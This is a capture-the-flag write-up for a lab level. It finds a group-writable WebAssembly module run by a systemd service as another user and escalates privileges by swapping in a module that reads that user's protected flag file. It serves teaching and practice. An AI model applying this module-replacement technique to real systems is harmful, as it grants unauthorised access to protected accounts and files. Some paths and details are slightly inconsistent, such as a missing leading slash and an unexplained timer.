# Level05

## Step 1: Checking user permissions

```bash
id
```

Output:

```text
uid=1006(level05) gid=1008(level05) groups=1008(level05),986(metaverse),1001(levelgroup)
```

We notice that the user `level05` belongs to an additional group
called `metaverse`.

## Step 2: Searching for files associated with the group

We search for files belonging to the `metaverse` group:

```bash
find / -type f -group metaverse 2>/dev/null
```

Output:

```text
/opt/snowcrash/level05/metaverse.wasm
```

## Step 3: Identifying the file type

```bash
file /opt/snowcrash/level05/metaverse.wasm
```

Output:

```text
WebAssembly (wasm) binary module version 0x1 (MVP)
```

The file is a compiled WebAssembly (WASM) binary module.

## Step 4: Checking file permissions

```bash
ls -l /opt/snowcrash/level05/metaverse.wasm
```

Output:

```text
-rw-rw-r-- 1 root metaverse 286 Jun 9 19:03 /opt/snowcrash/level05/metaverse.wasm
```

The file is owned by `root` and belongs to the `metaverse` group.

The permissions are:

- Owner: read and write.
- Group: read and write.
- Others: read only.

Since `level05` belongs to the `metaverse` group, the group write
permission represents a potential security weakness.

## Step 5: Searching for related systemd services

```bash
systemctl list-unit-files --type=service | grep -Ei 'metaverse|wasm'
```

Output:

```text
metaverse.service    static
```

We discover a systemd service called `metaverse.service`.

## Step 6: Examining the service configuration

```bash
systemctl cat metaverse.service
```

The configuration shows that:

- The service is defined as a one-shot service.
- It runs under the `flag05` user.
- It uses Wasmtime to execute a WebAssembly module.
- The runtime is configured with filesystem access using `--dir=/`.
- Standard output and standard error are redirected to the systemd journal.

## Initial analysis

The service executes a WebAssembly module under a different user
account, while the module has group write permissions.

This indicates a potential privilege separation vulnerability caused
by insecure file permissions and an overly permissive runtime
configuration.

## Step 7: writing `/tmp/flag05.wat` file

```bash
nano /tmp/flag05.wat
```

We are going to write a WebAssembly module that will open `/home/flag05/.flag`, read it and write its content into `tmp/flag05_result`.

```bash
wat2wasm /tmp/flag05.wat -o /tmp/flag05.wasm
```

## Step 8: extracting the flag

```bash
cp /tmp/flag05.wasm /opt/snowcrash/level05/metaverse.wasm
cat tmp/flag05_result
```

## Conclusion

The vulnerability is caused by insecure file permissions on a
group-writable WebAssembly module executed by a systemd service
running as `flag05`.

I created a custom WASI module to read the protected flag and
replaced the original module. The systemd timer triggered the
service, which executed my code with `flag05` privileges,
resulting in privilege escalation.

## References

- [CWE-732: Incorrect Permission Assignment for Critical Resource](https://cwe.mitre.org/data/definitions/732.html)
- [systemd.service](https://www.freedesktop.org/software/systemd/man/latest/systemd.service.html)
- [systemd.timer](https://www.freedesktop.org/software/systemd/man/latest/systemd.timer.html)
- [WebAssembly System Interface (WASI)](https://wasi.dev/)
- [Understanding WebAssembly text format](https://developer.mozilla.org/en-US/docs/WebAssembly/Guides/Understanding_the_text_format)